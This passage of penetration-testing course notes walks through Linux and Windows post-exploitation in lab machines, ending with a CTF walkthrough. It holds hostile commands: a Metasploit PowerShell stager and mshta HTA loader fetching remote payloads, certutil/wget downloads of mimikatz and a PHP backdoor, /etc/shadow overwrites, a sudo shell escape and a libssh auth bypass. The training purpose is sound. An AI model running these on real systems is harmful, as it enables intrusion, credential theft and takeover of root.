msf5 exploit(unix/ftp/vsftpd_234_backdoor) > ls -al /etc/cron*
```

**[3]** Automating Linux Local Enumeration.

- In addition to performing local enumeration manually, we can also automate the process with the help of a few scripts and MSF modules.
- While local enumeration techniques/commands are important to know, as a penetration tester, you will need to be time efficient. As a result, you will need to learn how to utilize various automated enumeration scripts.
- In addition to automating the process of enumerating information like system information, users & groups etc, these automated enumeration scripts will also provide you with additional information regarding the target system like; privilege escalation vulnerabilities, locally stored passwords etc.

**[4]** Linux Local Enum Scripts.

- LinEnum - LinEnum is a simple bash script that automates common Linux local enumeration checks in addition to identifying privilege escalation vulnerabilities.
- GitHub Repo: https://github.com/rebootuser/LinEnum

## PAGE 28

**[1]** Terminal plus text.

```text
meterpreter > cd /tmp
meterpreter > upload /root/Desktop/LinEnum.sh
[*] Uploading  : /root/Desktop/LinEnum.sh -> LinEnum.sh
[*] Uploaded -1.00 B of 45.54 KiB (-0.0%): /root/Desktop/LinEnum.sh -> LinEnum.sh
[*] Completed  : /root/Desktop/LinEnum.sh -> LinEnum.sh
```

We will now need to spawn a command shell session, this can be done by running the following command:

Command:

```text
shell
```

Command:

```text
/bin/bash -i
```

We can now run the LinEnum.sh script by running the following commands:

Command:

```text
chmod +x LinEnum.sh
```

Command:

```text
./LinEnum.sh
```

## PAGE 29

**[1]** Transferring Files To Target Systems.

- After obtaining initial access to a target system, you will need to transfer files to the target system.
- In some cases, you will not have access to the target system via a Meterpreter session, and as a result, you will need to use the inbuilt OS specific utilities to facilitate the transfer of files from your system to the target system.
- This process utilizes a two-step approach, where you will need to host the files you want to transfer on a web server and download the files hosted on the web server to the target system.

**[2]** Setting Up A Web Server With Python.

- Python comes with a built-in module known as SimpleHTTPServer (python2) and http.server (python3), that can be used to facilitate a simple HTTP server that gives you standard GET and HEAD request handlers.
- This module can be used to host files in any directory of your system. And can be implemented through a single command in your terminal.

**[3]** Terminal.

```text
C:\Temp>certutil -urlcache -f http://10.10.5.2/mimikatz.exe mimikatz.exe
CertUtil: -URLCache command completed successfully.
```

**[4]** Terminal.

```text
root@victim-1:/tmp# wget http://192.196.45.2/php-backdoor.php
```

## PAGE 30

**[1]** Terminal.

```text
root@victim-1:/tmp# ls
root@victim-1:/tmp# pwd
/tmp
root@victim-1:/tmp# /bin/bash -i
bash: cannot set terminal process group (8): Inappropriate ioctl for device
bash: no job control in this shell
root@victim-1:/tmp# exit
root@victim-1:/tmp# cat /etc/shells
# /etc/shells: valid login shells
/bin/sh
/bin/dash
/bin/bash
/bin/rbash
/bin/sh -i
/bin/sh: 0: can't access tty; job control turned off
# ls
# pwd
/tmp
# exit
python --version
Python 2.7.9
python -c 'import pty; pty.spawn("/bin/bash")'
root@victim-1:/tmp#
```

**[2]** Terminal.

```text
root@victim-1:/tmp# env
PWD=/tmp
SHLVL=2
_=/usr/bin/env
root@victim-1:/tmp# export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
root@victim-1:/tmp# export TERM=xterm
root@victim-1:/tmp# export SHELL=bash
root@victim-1:/tmp# env
SHELL=bash
TERM=xterm
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
PWD=/tmp
SHLVL=2
```

## PAGE 31

**[1]** Identifying PrivEsc Vulnerabilities.

- In order to elevate your privileges on Windows, you must first, identify privilege escalation vulnerabilities that exist on the target system.
- This process will differ greatly based on the type of target you gain access to. Privilege escalation on Windows can be performed through a plethora of techniques based on the version of Windows and the system's unique configuration.
- This process can be quite tedious and time consuming and as a result, it is recommended to automate the processes of identifying privilege escalation vulnerabilities. This can be done through the use of various automation scripts.

**[2]** PrivescCheck.

- PrivescCheck - This script aims to enumerate common Windows configuration issues that can be leveraged for local privilege escalation. It also gathers various information that might be useful for exploitation and/or post-exploitation.
- GitHub Repo: https://github.com/itm4n/PrivescCheck

**[3]** Terminal.

```text
msf5 exploit(multi/script/web_delivery) > set target PSH
msf5 exploit(multi/script/web_delivery) > set target PSH\ (Binary)
target => PSH (Binary)
msf5 exploit(multi/script/web_delivery) > set payload windows/shell/reverse_tcp
payload => windows/shell/reverse_tcp
msf5 exploit(multi/script/web_delivery) > set PSH-EncodedCommand false
```

## PAGE 32

**[1]** Terminal.

```text
msf5 exploit(multi/script/web_delivery) > set LHOST eth1
LHOST => 10.10.5.2
msf5 exploit(multi/script/web_delivery) > exploit
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Using URL: http://0.0.0.0:8080/sp195VMw8dqhM
[*] Local IP: http://10.10.5.2:8080/sp195VMw8dqhM
[*] Server started.
[*] Run the following command on the target machine:
powershell.exe -nop -w hidden -c [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;$z="echo ($env:temp+'\tP6285Rb.exe')"; (new-object System.Net.WebClient).DownloadFile('http://10.10.5.2:8080/sp195VMw8dqhM', $z); invoke-item $z
```

The PowerShell stager is one line in the capture; it is wrapped here.

**[2]** Terminal.

```text
msf5 post(multi/manage/shell_to_meterpreter) > set WIN_TRANSFER VBS
WIN_TRANSFER => VBS
msf5 post(multi/manage/shell_to_meterpreter) > show options

Module options (post/multi/manage/shell_to_meterpreter):

   Name          Current Setting  Required  Description
   ----          ---------------  --------  -----------
   HANDLER       true             yes       Start an exploit/multi/handler to receive the connection
   LHOST         10.10.5.2        no        IP of host that will receive the connection from the payload (Will try to auto detect).
   LPORT         4433             yes       Port for payload to connect to.
   SESSION       1                yes       The session to run this module on.

msf5 post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Name   Type   Information                        Connection
  --  ----   ----   -----------                        ----------
  1   shell  x86/windows  10.10.5.2:4444 -> 10.2.31.230:49717 (10.2.31.230)
```

**[3]** Terminal.

```text
meterpreter > migrate 3624
[*] Migrating from 5460 to 3624...
[*] Migration completed successfully.
meterpreter > getuid
Server username: ATTACKDEFENSE\student
meterpreter > getprivs

Enabled Process Privileges
==========================

Name
----
SeChangeNotifyPrivilege
SeIncreaseWorkingSetPrivilege
```

## PAGE 33

**[1]** Terminal.

```text
C:\Users\student\Desktop\PrivescCheck>powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
```

**[2]** Terminal, two panes.

Left pane:

```text
root@attackdefense:~# psexec.py Administrator@10.4.21.189
Impacket v0.9.22.dev1+20200929.152157.fe642b24 - Copyright 2020 SecureAuth Corporation

Password:
[*] Requesting shares on 10.4.21.189.....
[*] Found writable share ADMIN$
[*] Uploading file TFoLfzMu.exe
[*] Opening SVCManager on 10.4.21.189.....
[*] Creating service RPgH on 10.4.21.189.....
[*] Starting service RPgH.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.1457]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system

C:\Windows\system32>net user

User accounts for \\
-------------------------------------------------------------------------------
Administrator            DefaultAccount           Guest
student                  WDAGUtilityAccount
The command completed with one or more errors.

C:\Windows\system32>whoami
```

## PAGE 34

**[1]** Text plus terminal.

We are running as a student user. We will run the PrivescCheck PowerShell script to find possible misconfiguration issues that can be leveraged for local privilege escalation.

Step 3: Switch current folder to PrivescCheck folder.

Commands:

```text
cd C:\Users\student\Desktop\PrivescCheck
ls
```

```text
PS C:\Users\student> cd C:\Users\student\Desktop\PrivescCheck
PS C:\Users\student\Desktop\PrivescCheck> ls

    Directory: C:\Users\student\Desktop\PrivescCheck

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----        6/15/2021  11:32 AM                .git
-a----        6/14/2021   9:38 AM           5112 Build.ps1
-a----        6/14/2021   9:38 AM           4812 CHANGELOG
-a----        6/14/2021   9:38 AM           3473 INFORMATION.md
-a----        6/14/2021   9:38 AM           1522 LICENSE
-a----        6/14/2021   9:38 AM         137714 PrivescCheck.ps1
-a----        6/14/2021   9:38 AM         301684 PrivescCheckOld.ps1
-a----        6/14/2021   9:38 AM           3042 README.md
```

Step 4: Running PrivescCheck.ps1 script.

Commands:

```text
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck"
```

## PAGE 35

**[1]** Text plus terminal.

We have received the report and we can notice that we found WinLogon credentials.

Investigate WinLogon output.

```text
| TEST | CREDS > WinLogon | VULN |
| DESC | Parse the Winlogon registry keys and check whether |
|      | they contain any clear-text password. Entries that |
|      | have an empty password field are filtered out.     |

[*] Found 1 result(s).

Domain   :
Username : administrator
Password : hello_123321
```

We have found an administrator user credential. i.e administrator:hello_123321.

Step 5: We are running a command prompt i.e cmd.exe as an administrator user using discovered credential and runas.exe.

Commands:

```text
runas.exe /user:administrator cmd
hello_123321
whoami
```

## PAGE 36

**[1]** Text plus terminal.

We are running cmd.exe as an administrator.

Switch to the Kali Machine

Step 6: Running the hta_server module to gain the meterpreter shell. Start msfconsole.

Commands:

```text
msfconsole -q
use exploit/windows/misc/hta_server
exploit
```

"This module hosts an HTML Application (HTA) that when opened will run a payload via Powershell."

```text
msf6 > use exploit/windows/misc/hta_server
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf6 exploit(windows/misc/hta_server) > exploit
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.

[*] Started reverse TCP handler on 10.10.31.2:4444
[*] Using URL: http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta
[*] Server started.
```

Copy the generated payload i.e "http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta" and run it on cmd.exe with mshta command to gain the meterpreter shell.

Note: You need to execute the below payload on the cmd.exe.

Switch to Victim Machine

Step 7: Gaining a meterpreter shell.

Commands:

```text
mshta.exe http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta
```

## PAGE 37

**[1]** Text plus terminal.

Copy the generated payload i.e "http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta" and run it on cmd.exe with mshta command to gain the meterpreter shell.

Note: You need to execute the below payload on the cmd.exe.

Switch to Victim Machine

Step 7: Gaining a meterpreter shell.

Commands:

```text
mshta.exe http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta
```

Note: You need to use your own Metasploit HTA server link.

```text
Administrator: cmd (running as ATTACKDEFENSE\administrator)
Microsoft Windows [Version 10.0.17763.1457]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
attackdefense\administrator

C:\Windows\system32>mshta.exe http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta
C:\Windows\system32>
```

We can expect a meterpreter shell.

**[2]** Terminal.

```text
find / -not -type l -perm -o+w
```

The command is cut off at the right edge of the capture.

**[3]** Terminal.

```text
student@attackdefense:~$ cat /etc/shadow
root:*:17764:0:99999:7:::
daemon:*:17764:0:99999:7:::
bin:*:17764:0:99999:7:::
sys:*:17764:0:99999:7:::
sync:*:17764:0:99999:7:::
```

## PAGE 38

**[1]** Terminal.

```text
student@attackdefense:~$ ls -al /etc/shadow
-rw-rw-rw- 1 root shadow 523 Sep 23  2018 /etc/shadow
student@attackdefense:~$ openssl passwd -1 -salt abc password
$1$abc$BXBgpb9BZcZhxXLgbee.0s/
student@attackdefense:~$ vim /etc/shadow
```

**[2]** Text plus terminal.

```text
student@target:~$ openssl passwd -1 -salt abc password
$1$abc$BXBgpb9BZcZhxXLgbee.0s/
student@target:~$
```

Step 7: Copy the generated entry and add it to the root record in /etc/shadow

Command:

```text
vim /etc/shadow
```

## PAGE 39

**[1]** Text plus terminal.

Step 4: There is no specific hint given in this challenge, so start with finding setuid program approach.

Command:

```text
find / -user root -perm -4000 -exec ls -ldb {} \;
```

```text
student@target:~$ find / -user root -perm -4000 -exec ls -ldb {} \;
find: '/etc/ssl/private': Permission denied
find: '/var/lib/apt/lists/partial': Permission denied
find: '/var/cache/ldconfig': Permission denied
find: '/var/cache/apt/archives/partial': Permission denied
-rwsr-xr-x 1 root root 43088 May 16  2018 /bin/mount
-rwsr-xr-x 1 root root 44664 Jan 25  2018 /bin/su
-rwsr-xr-x 1 root root 26696 May 16  2018 /bin/umount
find: '/root': Permission denied
find: '/proc/tty/driver': Permission denied
find: '/proc/32/task/32/fd/12': No such file or directory
find: '/proc/32/task/32/fdinfo/12': No such file or directory
find: '/proc/32/fd/1': No such file or directory
find: '/proc/32/fdinfo/1': No such file or directory
-rwsr-xr-x 1 root root 59640 Jan 25  2018 /usr/bin/passwd
-rwsr-xr-x 1 root root 75824 Jan 25  2018 /usr/bin/gpasswd
-rwsr-xr-x 1 root root 44528 Jan 25  2018 /usr/bin/chsh
-rwsr-xr-x 1 root root 40344 Jan 25  2018 /usr/bin/newgrp
-rwsr-xr-x 1 root root 76496 Jan 25  2018 /usr/bin/chfn
-rwsr-xr-x 1 root root 149080 Jan 18  2018 /usr/bin/sudo
student@target:~$
```

Step 5: No anomaly is there. Move on to finding misconfigured sudo. Check the current sudo capabilities.

Command:

```text
sudo -l
```

## PAGE 40

**[1]** Terminal.

```text
student@target:~$ sudo man ls
LS(1)                        User Commands                        LS(1)

NAME
       ls - list directory contents

SYNOPSIS
       ls [OPTION]... [FILE]...

DESCRIPTION
       List information about the FILEs (the current directory by default).
       Sort entries alphabetically if none of -cftuvSUX nor --sort is specified.

       Mandatory arguments to long options are mandatory for short options too.

       -a, --all
              do not ignore entries starting with .

       -A, --almost-all
              do not list implied . and ..

       --author
              with -l, print the author of each file

       -b, --escape
              print C-style escapes for nongraphic characters

       --block-size=SIZE
              scale sizes by SIZE before printing them; e.g.,
              '--block-size=M' prints sizes in units of 1,048,576 bytes

       -B, --ignore-backups
```

Command:

```text
!/bin/bash
```

## PAGE 41

**[1]** Lab brief, CTF 1.

Host & Network Penetration Testing: Post-Exploitation CTF 1

Lab Environment

In this lab environment, you will be provided with GUI access to a Kali Linux machine. Two machines are accessible at http://target1.ine.local and http://target2.ine.local.

Objective: Execute Post-Exploitation techniques on the target to uncover hidden flags and fully exploit the compromised environment.

Flags to Capture:

- Flag 1: The file that stores user account details is worth a closer look. (target1.ine.local)
- Flag 2: User groups might reveal more than you expect.
- Flag 3: Scheduled tasks often have telling names. Investigate the cron jobs to uncover the secret.
- Flag 4: DNS configurations might point you in the right direction. Also, explore the home directories for stored credentials.
- Flag 5: Use the discovered credentials to gain higher privileges and explore the root's home directory on target2.ine.local.

Tools

The best tools for this lab are:

- Nmap
- FTP
- OpenSSL

**[2]** Terminal.

```text
nmap -Pn -sS -A -p- target1.ine.local

Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-29 22:16 IST
Nmap scan report for target1.ine.local (192.197.55.4)
Host is up (0.000056s latency).
Not shown: 65534 closed tcp ports (reset)

PORT   STATE SERVICE VERSION
22/tcp open  ssh     libssh 0.8.3 (protocol 2.0)
| ssh-hostkey:
|_  2048 31:e2:1d:f1:b2:39:0c:a3:ec:db:01:4a:eb:a2:39:c7 (RSA)

MAC Address: 02:42:C0:C5:37:04 (Unknown)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop

TRACEROUTE
HOP RTT     ADDRESS
1   0.06 ms target1.ine.local (192.197.55.4)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 4.31 seconds

searchsploit libssh

Exploit Title                                          |  Path
------------------------------------------------------- | -------------------
libssh - Authentication Bypass                          |  linux/remote/45638.py
libssh 0.7.6 / 0.8.4 - Unauthorized Access              |  linux/remote/46307.py
```

**[3]** Terminal.

```text
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > setg rhosts target1.ine.local
rhosts => target1.ine.local
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > show options

Module options (auxiliary/scanner/ssh/libssh_auth_bypass):

   Name           Current Setting    Required  Description
   ----           ---------------    --------  -----------
   CHECK_BANNER   true               no        Check banner for libssh
   CMD                               no        Command or alternative shell
   CreateSession  true               no        Create a new session for every successful login
   RHOSTS         target1.ine.local  yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT          22                 yes       The target port
   SPAWN_PTY      true               no        Spawn a PTY
   THREADS        1                  yes       The number of concurrent threads (max one per host)

Auxiliary action:

   Name   Description
   ----   -----------
   Shell  Spawn a shell
```

## PAGE 42

**[1]** Terminal.

```text
msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > run
[*] 192.197.55.4:22 - Attempting authentication bypass
[*] Attempting "Shell" Action, see "show actions" for more details
[*] Command shell session 1 opened (192.197.55.2:32807 -> 192.197.55.4:22) at 2026-11-29 22:22:56 +0530
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions

Active sessions
===============

  Id  Name   Type   Information                                              Connection
  --  ----   ----   -----------                                              ----------
  1   shell  libssh Authentication Bypass Scanner (SSH-2.0-libssh_0.8.3)  192.197.55.2:32807 -> 192.197.55.4:22 (192.197.55.4)

msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions 1
[*] Starting interaction with 1...

Shell Banner:
_[?2004hsh-5.2$
sh-5.2$

Background session 1? [y/N]  y

msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[!] SESSION may not be compatible with this module:
[!]  * Unknown session platform. This module works with: Linux, OSX, Unix, Solaris, BSD, Windows.
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.197.55.2:4433
[*] Command stager progress: 100.00% (773/773 bytes)

msf6 auxiliary(scanner/ssh/libssh_auth_bypass) > sessions

Active sessions
===============

  Id  Name   Type   Information                                              Connection
  --  ----   ----   -----------                                              ----------
  1   shell  libssh Authentication Bypass Scanner (SSH-2.0-libssh_0.8.3)  192.197.55.2:32807 -> 192.197.55.4:22 (192.197.55.4)
```

**[2]** Terminal.

```text
sh-5.2$ whoami
user
sh-5.2$ id
uid=1000(user) gid=1000(user) groups=1000(user)
sh-5.2$ host
sh: host: command not found
sh-5.2$ hostname
sh: hostname: command not found
sh-5.2$ cat /etc/passwd
root:x:0:0::/root:/usr/bin/bash
alpm:x:980:980:Arch Linux Package Management:/:/usr/bin/nologin
bin:x:1:1::/:/usr/bin/nologin
daemon:x:2:2::/:/usr/bin/nologin
mail:x:8:12::/var/spool/mail:/usr/bin/nologin
ftp:x:14:11::/srv/ftp:/usr/bin/nologin
http:x:33:33::/srv/http:/usr/bin/nologin
nobody:x:65534:65534:Kernel Overflow User:/:/usr/bin/nologin
dbus:x:81:81:System Message Bus:/:/usr/bin/nologin
systemd-coredump:x:979:979:systemd Core Dumper:/:/usr/bin/nologin
systemd-network:x:978:978:systemd Network Management:/:/usr/bin/nologin
systemd-oom:x:977:977:systemd Userspace OOM Killer:/:/usr/bin/nologin
systemd-journal-remote:x:976:976:systemd Journal Remote:/:/usr/bin/nologin
systemd-resolve:x:975:975:systemd Resolver:/:/usr/bin/nologin
systemd-timesync:x:974:974:systemd Time Synchronization:/:/usr/bin/nologin
tss:x:973:973:tss user for tpm2:/:/usr/bin/nologin
uuidd:x:68:68::/:/usr/bin/nologin
user:x:1000:1000::/home/user:/usr/bin/bash
FLAG1_a59a6cfaa3d0494191b966fd9a8318af:x:1001:984::/home/FLAG1_a59a6cfaa3d0494191b966fd9a8318af:/usr/bin/bash
sh-5.2$
```

## PAGE 43

**[1]** Terminal.

```text
sh-5.2$ cat /etc/group
```

**[2]** Terminal.

```text
tss:x:973:
uuidd:x:68:
user:x:1000:
# FLAG2_87fb2628f36f41389a9a06933506957f
```

**[3]** Terminal.

```text
sh-5.2$ cat /etc/crontab
# /etc/crontab: configuration file for cron

# See cron(8) and crontab(5) for details.

# mh dom mon dow user  command
sh-5.2$ ls -la /etc/cron*
-rw-r--r-- 1 root root  74 Apr  8  2024 /etc/cron.deny
-rw-r--r-- 1 root root 119 Apr  8  2024 /etc/crontab

/etc/cron.d:
total 20
drwxr-xr-x 1 root root 4096 Nov 29 16:39 .
drwxr-xr-x 1 root root 4096 Nov 29 16:39 ..
-rw-r--r-- 1 root root  128 Apr  8  2024 0hourly
-rw-r--r-- 1 root root   66 Nov 29 16:39 FLAG3_0dec59c4c21c420bbe19ac7ea49a7542

/etc/cron.daily:
total 12
drwxr-xr-x 2 root root 4096 Apr  8  2024 .
drwxr-xr-x 1 root root 4096 Nov 29 16:39 ..

/etc/cron.hourly:
total 16
drwxr-xr-x 2 root root 4096 Nov 14  2024 .
drwxr-xr-x 1 root root 4096 Nov 29 16:39 ..
-rwxr-xr-x 1 root root  843 Apr  8  2024 0anacron

/etc/cron.monthly:
total 12
drwxr-xr-x 2 root root 4096 Apr  8  2024 .
drwxr-xr-x 1 root root 4096 Nov 29 16:39 ..

/etc/cron.weekly:
total 12
drwxr-xr-x 2 root root 4096 Apr  8  2024 .
drwxr-xr-x 1 root root 4096 Nov 29 16:39 ..
```

## PAGE 44

**[1]** Terminal.

```text
sh-5.2$ cat /etc/hosts
127.0.0.1       localhost
::1             localhost ip6-localhost ip6-loopback
fe00::0         ip6-localnet
ff00::0         ip6-mcastprefix
ff02::1         ip6-allnodes
ff02::2         ip6-allrouters
192.197.55.2    INE
192.197.55.3    target2.ine.local
192.197.55.4    target1.ine.local target1
#FLAG4_cb65bbf9c1ed4da9b62aa1015f39ba97
```

**[2]** Terminal.

```text
sh-5.2$ find / -type f -name '*cred*.txt' 2>/dev/null
/home/user/credentials.txt
sh-5.2$ cat /home/user/credentials.txt
sh: ce/user/credentials.txt: No such file or directory
sh-5.2$ pwd
/
sh-5.2$ cd /home/user
sh-5.2$ ls
credentials.txt
sh-5.2$ cat credentials.txt
john:Pass@john123
```

## PAGE 45

**[1]** Terminal.

```text
john@target2:~$ whoami
john
john@target2:~$ id
uid=1000(john) gid=1000(john) groups=1000(john)
john@target2:~$ hostname
target2.ine.local
john@target2:~$ id
uid=1000(john) gid=1000(john) groups=1000(john)
john@target2:~$ sudo -l
-bash: sudo: command not found
john@target2:~$ sudo -l
-bash: sudo: command not found
```

**[2]** Terminal.

```text
john@target2:~$ find / -perm -4000 -type f 2>/dev/null
/usr/lib/telnetlogin
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/mount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/umount
/usr/sbin/unix_chkpwd
/usr/sbin/pam_extrausers_chkpwd
/usr/sbin/postdrop
/usr/sbin/postqueue
/usr/bin/chage
/usr/bin/expiry
/usr/bin/ssh-agent
```

## PAGE 46

**[1]** Terminal.

```text
john@target2:~$ find / -perm -4000 -type f -ls 2>/dev/null
5392905   16 -rwsr-xr--   1 root     telnetd     14728 Mar 24  2022 /usr/lib/telnetlogin
5325292  332 -rwsr-xr-x   1 root     root       338536 Jun 26  2024 /usr/lib/openssh/ssh-keysign
5324645   36 -rwsr-xr--   1 root     messagebus  35112 Oct 25  2022 /usr/lib/dbus-1.0/dbus-daemon-launch-helper
5134972   72 -rwsr-xr-x   1 root     root        72712 Feb  6  2024 /usr/bin/chfn
5135114   60 -rwsr-xr-x   1 root     root        59976 Feb  6  2024 /usr/bin/passwd
5135098   48 -rwsr-xr-x   1 root     root        47488 Apr  9  2024 /usr/bin/mount
5134978   44 -rwsr-xr-x   1 root     root        44808 Feb  6  2024 /usr/bin/chsh
5135040   72 -rwsr-xr-x   1 root     root        72072 Feb  6  2024 /usr/bin/gpasswd
5135103   40 -rwsr-xr-x   1 root     root        40496 Feb  6  2024 /usr/bin/newgrp
5135178   56 -rwsr-xr-x   1 root     root        55680 Apr  9  2024 /usr/bin/su
5135204   36 -rwsr-xr-x   1 root     root        35200 Apr  9  2024 /usr/bin/umount

john@target2:~$ ls -la /usr/lib/telnetlogin
-rwsr-xr-- 1 root telnetd 14728 Mar 24  2022 /usr/lib/telnetlogin
john@target2:~$ file /usr/lib/telnetlogin
/usr/lib/telnetlogin: setuid ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=2d35723f05f928ff2982881fd1d9e6908101e55d, for GNU/Linux 3.2.0, stripped
```

**[2]** Terminal.

```text
john@target2:~$ strings /usr/lib/telnetlogin
-bash: strings: command not found
john@target2:~$ su -
Password:
su: Authentication failure
john@target2:~$ su -
Password:
su: Authentication failure
john@target2:~$ su -
Password:
su: Authentication failure
```

**[3]** Terminal.

```text
USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root         1  0.0  0.0   2892  1752 ?        Ss   16:39   0:00 /bin/sh -c /home/start.sh
root         7  0.0  0.0   4364  3256 ?        S    16:39   0:00 /bin/bash /home/start.sh
root        44  0.0  0.0   6780  4640 ?        Ss   16:39   0:00 /usr/sbin/apache2 -k start
www-data    47  0.0  0.0 1998628  6320 ?        Sl   16:39   0:00 /usr/sbin/apache2 -k start
www-data    48  0.0  0.0 1998532  6604 ?        Sl   16:39   0:00 /usr/sbin/apache2 -k start
root       122  0.0  0.0  15432  5848 ?        Ss   16:39   0:00 sshd: /usr/sbin/sshd [listener] 0 of 10-100 startups
root       731  0.0  0.0  41232  4648 ?        Ss   16:39   0:00 /usr/lib/postfix/sbin/master -w
postfix    732  0.0  0.0  41560  7136 ?        Ss   16:39   0:00 pickup -l -t unix -u -c
postfix    733  0.0  0.0  41604  6960 ?        Ss   16:39   0:00 qmgr -l -t unix -u
root       734  0.0  0.0  34088 27108 ?        Ss   16:39   0:00 /usr/bin/python3 /usr/bin/supervisord -n
postfix    738  0.0  0.0  47332 12228 ?        Ss   16:46   0:00 tlsmgr -l -t unix -u -c
root       757  0.0  0.0  17156 11012 ?        Ss   17:08   0:00 sshd: john [priv]
john       768  0.0  0.0  17412  8152 ?        R    17:09   0:00 sshd: john@pts/0
john       769  0.0  0.0   5048  4068 pts/0    Ss   17:09   0:00 -bash
john       801  0.0  0.0   7484  3092 pts/0    R+   17:14   0:00 ps aux
```

**[4]** Terminal.

```text
supervisord -n
openssl passwd -6 -salt saltsalt 'Pwn3d!123'
$6$saltsalt$gUS4vRxXw.LziguQLCMU4wLBc5h0jtstJ8tfD1l2X1B5eekPK/b4xfKvcQG6bA/PrkFCmWMoWjYhUf6iV1YrFU.
```

## PAGE 47

**[1]** Terminal, nano editor.

```text
GNU nano 6.2

root:$6$saltsalt$gUS4vRxXw.LziguQLCMU4wLBc5h0jtstJ8tfD1l2X1B5eekPK/b4xfKvcQG6bA/PrkFCmWMoWjYhUf6iV1YrFU.:19977:0:99999:7:::
daemon:*:19977:0:99999:7:::
bin:*:19977:0:99999:7:::
sys:*:19977:0:99999:7:::
sync:*:19977:0:99999:7:::
games:*:19977:0:99999:7:::
man:*:19977:0:99999:7:::
lp:*:19977:0:99999:7:::
mail:*:19977:0:99999:7:::
news:*:19977:0:99999:7:::
uucp:*:19977:0:99999:7:::
proxy:*:19977:0:99999:7:::
www-data:*:19977:0:99999:7:::
backup:*:19977:0:99999:7:::
list:*:19977:0:99999:7:::
irc:*:19977:0:99999:7:::
gnats:*:19977:0:99999:7:::
nobody:*:19977:0:99999:7:::
_apt:*:19977:0:99999:7:::
systemd-network:*:20041:0:99999:7:::
systemd-resolve:*:20041:0:99999:7:::
mysql:!:20041:0:99999:7:::
messagebus:*:20041:0:99999:7:::
ntp:*:20041:0:99999:7:::
postfix:*:20041:0:99999:7:::
dovecot:*:20041:0:99999:7:::
dovenull:*:20041:0:99999:7:::
bind:*:20041:0:99999:7:::
sshd:*:20041:0:99999:7:::
Debian-snmp:!:20041:0:99999:7:::
telnetd:*:20041:0:99999:7:::
john:$y$j9T$Wg2TIAWOkbGDxz1IzXUui.$N66TM9AMByo3/dpqEOKDjJ87y7jKpt.hzsFOAKEFpgMC:20041:0:99999:7:::
```

**[2]** Terminal.

```text
john@target2:~$ su root
Password:
root@target2:/home/john# id
uid=0(root) gid=0(root) groups=0(root)
```

**[3]** Terminal.

```text
root@target2:~# ls
flag.txt
root@target2:~# cat flag.txt
FLAG5_683c47b49468434aab3e029b3d038e1a
```

## PAGE 48

**[1]** Establishing Persistence On Windows.

- Persistence consists of techniques that adversaries use to keep access to systems across restarts, changed credentials, and other interruptions that could cut off their access. Techniques used for persistence include any access, action, or configuration changes that let them maintain their foothold on systems, such as replacing or hijacking legitimate code or adding startup code. - MITRE ATT&CK
- Gaining an initial foothold is not enough, you need to setup and maintain persistent access to your targets.

Note: The persistence technique you use will need to be in accordance with the rules of engagement laid out and agreed upon with the client.

**[2]** Terminal.

```text
root@attackdefense:~# nmap -sV 10.2.31.23

Starting Nmap 7.91 ( https://nmap.org ) at 2022-02-17 02:29 IST
Nmap scan report for 10.2.31.23
Host is up (0.0025s latency).
Not shown: 989 closed ports

PORT      STATE SERVICE       VERSION
80/tcp    open  http          HttpFileServer httpd 2.3
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49156/tcp open  msrpc         Microsoft Windows RPC
49163/tcp open  msrpc         Microsoft Windows RPC

Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
